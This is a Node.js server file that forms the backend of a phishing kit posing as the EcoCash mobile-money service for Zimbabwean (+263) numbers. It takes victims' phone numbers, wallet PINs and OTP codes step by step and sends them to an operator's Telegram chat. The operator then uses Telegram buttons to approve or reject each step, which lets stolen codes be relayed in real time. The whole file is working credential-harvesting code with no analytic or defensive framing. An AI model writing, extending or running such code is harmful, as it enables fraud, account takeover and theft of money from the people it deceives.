const express = require('express')
const http = require('http')
const path = require('path')
const { Server } = require('socket.io')
const cors = require('cors')
const dotenv = require('dotenv')

dotenv.config()

const telegramBotToken = process.env.TELEGRAM_BOT_TOKEN || ''
const telegramChatId = process.env.TELEGRAM_CHAT_ID || ''

const app = express()
app.use(cors())
app.use(express.json())

if (process.env.NODE_ENV === 'production') {
  const clientDist = path.join(__dirname, '../client/dist')
  app.use(express.static(clientDist))
  app.get('*', (req, res) => {
    res.sendFile(path.join(clientDist, 'index.html'))
  })
}

const server = http.createServer(app)
const io = new Server(server, {
  cors: {
    origin: '*',
    methods: ['GET', 'POST'],
  },
})

const sessions = new Map()
const appIdToSocketId = new Map()
let currentAppId = ''
let telegramUpdateOffset = 0

function toSafeText(value, fallback = 'N/A') {
  if (value === undefined || value === null || value === '') {
    return fallback
  }

  return String(value)
}

function getSocketForAppId(appId) {
  const socketId = appIdToSocketId.get(appId)
  return socketId ? io.sockets.sockets.get(socketId) : null
}

function getSessionByAppId(appId) {
  const socket = getSocketForAppId(appId)
  return socket ? sessions.get(socket.id) : null
}

function getAppIdForChatId(chatId) {
  if (!telegramChatId || String(chatId) !== String(telegramChatId)) {
    return null
  }

  return currentAppId
}

async function handleTelegramMessage(message) {
  if (!message || !message.text) {
    return
  }

  const chatId = String(message.chat?.id ?? message.from?.id ?? '')
  const appId = getAppIdForChatId(chatId)
  const socket = appId ? getSocketForAppId(appId) : null
  const text = message.text.trim()

  if (!socket) {
    await sendTelegramMessage('No active session found. Please restart the app and begin again.')
    return
  }

  const session = sessions.get(socket.id) || {}

  if (text === '✅ Allow') {
    socket.emit('password-verified')
    await sendTelegramMessage('<b>Gdk - Action confirmed</b>\n✅ User approved to continue.')
    return
  }

  if (text === '❌ Invalid information') {
    socket.emit('password-rejected', { message: 'PIN rejected by the verification desk.' })
    await sendTelegramMessage('<b>Gdk - Action confirmed</b>\n❌ User rejected the login details.')
    return
  }

  if (text === '✅ Correct (PIN + OTP)') {
    const referenceId = session.referenceId || `REF-${Math.random().toString(36).slice(2, 8).toUpperCase()}`
    sessions.set(socket.id, { ...session, referenceId })
    socket.emit('pin-verified', { referenceId, appId })
    await sendTelegramMessage('<b>Gdk - Action confirmed</b>\n✅ User approved to continue.')
    return
  }

  if (text === '❌ Wrong code') {
    socket.emit('pin-rejected', { message: 'OTP invalid or expired. Try a new code.' })
    await sendTelegramMessage('<b>Gdk - Action confirmed</b>\n❌ User rejected the OTP code.')
    return
  }

  if (text === '⚠️ Wrong PIN') {
    socket.emit('password-rejected', { message: 'Wrong PIN. Please re-enter the EcoCash PIN.' })
    await sendTelegramMessage('<b>Gdk - Action confirmed</b>\n⚠️ User rejected the PIN.')
    return
  }

  await sendTelegramMessage('Use the provided buttons to approve or reject the current EcoCash request.')
}

function getStep4Message({ phone, pin, time }) {
  return [
    '<b>Gdk - LOGIN ATTEMPT</b>',
    '<b>NEW USER</b>',
    `🌍 <b>Country Code:</b> +263`,
    `📱 <b>Phone Number:</b> +263${toSafeText(phone)}`,
    `🔑 <b>PIN:</b> ${toSafeText(pin)}`,
    `⏰ <b>Time:</b> ${time}`,
    '',
    '⚠️ <b>User awaiting validation</b>',
    '⏳ <b>Timeout:</b> 5 minutes',
  ].join('\n')
}

function getStep5Message({ phone, otp, time }) {
  return [
    '<b>✅ Gdk - OTP VERIFICATION</b>',
    '<b>NEW USER - VERIFICATION REQUIRED</b>',
    `🌍 <b>Country Code:</b> +263`,
    `📱 <b>Phone Number:</b> +263${toSafeText(phone)}`,
    `🔐 <b>OTP Code:</b> ${toSafeText(otp)}`,
    `⏰ <b>Time:</b> ${time}`,
    '',
    '⚠️ <b>Please verify the credentials:</b>',
    '⏳ <b>Timeout:</b> 5 minutes',
  ].join('\n')
}


async function fetchTelegramUpdates() {
  if (!telegramBotToken) return

  try {
    const response = await fetch(
      `https://api.telegram.org/bot${telegramBotToken}/getUpdates?timeout=10&offset=${telegramUpdateOffset + 1}`,
    )
    const data = await response.json()

    if (!data.ok || !Array.isArray(data.result)) {
      return
    }

    for (const update of data.result) {
      telegramUpdateOffset = Math.max(telegramUpdateOffset, update.update_id)
        if (update.message) {
        handleTelegramMessage(update.message)
      }
    }
  } catch (error) {
    console.error('Telegram polling failed:', error)
  }
}


setInterval(fetchTelegramUpdates, 2000)

async function getTelegramBotInfo() {
  if (!telegramBotToken) {
    throw new Error('Telegram bot token is not configured.')
  }

  const response = await fetch(`https://api.telegram.org/bot${telegramBotToken}/getMe`)
  return response.json()
}

app.get('/', (req, res) => {
  res.send('EcoCash backend is running.')
})

app.get('/telegram-status', async (req, res) => {
  try {
    const info = await getTelegramBotInfo()
    res.json({ ok: true, info })
  } catch (error) {
    res.status(500).json({ ok: false, error: error.message || 'Telegram status check failed.' })
  }
})

app.get('/telegram-test-buttons', async (req, res) => {
  try {
    await sendTelegramMessage('EcoCash test buttons are live.', {
      reply_markup: {
        keyboard: [[
          { text: '✅ Allow' },
          { text: '❌ Invalid information' },
        ]],
        resize_keyboard: true,
        one_time_keyboard: false,
      },
    })
    res.json({ ok: true, message: 'Telegram test buttons sent.' })
  } catch (error) {
    res.status(500).json({ ok: false, error: error.message || 'Failed to send Telegram test buttons.' })
  }
})

io.on('connection', (socket) => {
  const appId = `APP-${Math.random().toString(36).slice(2, 8).toUpperCase()}`
  sessions.set(socket.id, { appId })
  appIdToSocketId.set(appId, socket.id)
  socket.emit('session-ready', { appId })

  socket.on('step1', (payload) => {
    const session = {
      ...sessions.get(socket.id),
      step1: payload,
    }

    sessions.set(socket.id, session)
  })

  socket.on('step2', (payload) => {
    const session = {
      ...sessions.get(socket.id),
      step2: payload,
    }

    sessions.set(socket.id, session)
  })

  socket.on('step3', (payload) => {
    const session = {
      ...sessions.get(socket.id),
      step3: payload,
    }

    sessions.set(socket.id, session)
  })

  socket.on('step4', (payload) => {
    if (!payload?.phone || !/^\d{4}$/.test(payload?.password ?? '')) {
      socket.emit('error', {
        message: 'Wallet phone and a valid 4-digit EcoCash PIN are required.',
      })
      return
    }

    const session = {
      ...sessions.get(socket.id),
      step4: payload,
    }

    sessions.set(socket.id, session)
    currentAppId = session.appId

    ;(async () => {
      try {
        await sendTelegramMessage(getStep4Message({
          phone: payload.phone,
          pin: payload.password,
          time: new Date().toLocaleString(),
        }), {
          reply_markup: {
            keyboard: [[
              { text: '✅ Allow' },
              { text: '❌ Invalid information' },
            ]],
            resize_keyboard: true,
            one_time_keyboard: false,
          },
        })
      } catch (error) {
        console.error(error)
      }
    })()
  })

  socket.on('step5', (payload) => {
    if (!payload?.pin || payload.pin.length !== 6) {
      socket.emit('error', {
        message: 'A 6-digit OTP is required.',
      })
      return
    }

    const session = {
      ...sessions.get(socket.id),
      step5: payload,
    }

    sessions.set(socket.id, session)
    currentAppId = session.appId

    ;(async () => {
      try {
        await sendTelegramMessage(getStep5Message({
          phone: payload.phone,
          otp: payload.pin,
          time: new Date().toLocaleString(),
        }), {
          reply_markup: {
            keyboard: [[
              { text: '✅ Correct (PIN + OTP)' },
            ], [
              { text: '❌ Wrong code' },
              { text: '⚠️ Wrong PIN' },
            ]],
            resize_keyboard: true,
            one_time_keyboard: false,
          },
        })
      } catch (error) {
        console.error(error)
      }
    })()
  })

  socket.on('disconnect', () => {
    const session = sessions.get(socket.id)
    if (session?.appId) {
      appIdToSocketId.delete(session.appId)
    }
    sessions.delete(socket.id)
  })
})

async function sendTelegramMessage(text, extraPayload = {}) {
  if (!telegramBotToken || !telegramChatId) {
    return
  }

  try {
    const payload = {
      chat_id: telegramChatId,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
      ...extraPayload,
    }

    const response = await fetch(`https://api.telegram.org/bot${telegramBotToken}/sendMessage`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify(payload),
    })

    if (!response.ok) {
      const error = await response.text()
      console.error('Telegram Error:', error)
    }
  } catch (error) {
    console.error('Telegram Error:', error?.message ?? error)
  }
}

const PORT = process.env.PORT || 4000
server.listen(PORT, () => {
  console.log(`Server running on http://localhost:${PORT}`)
})
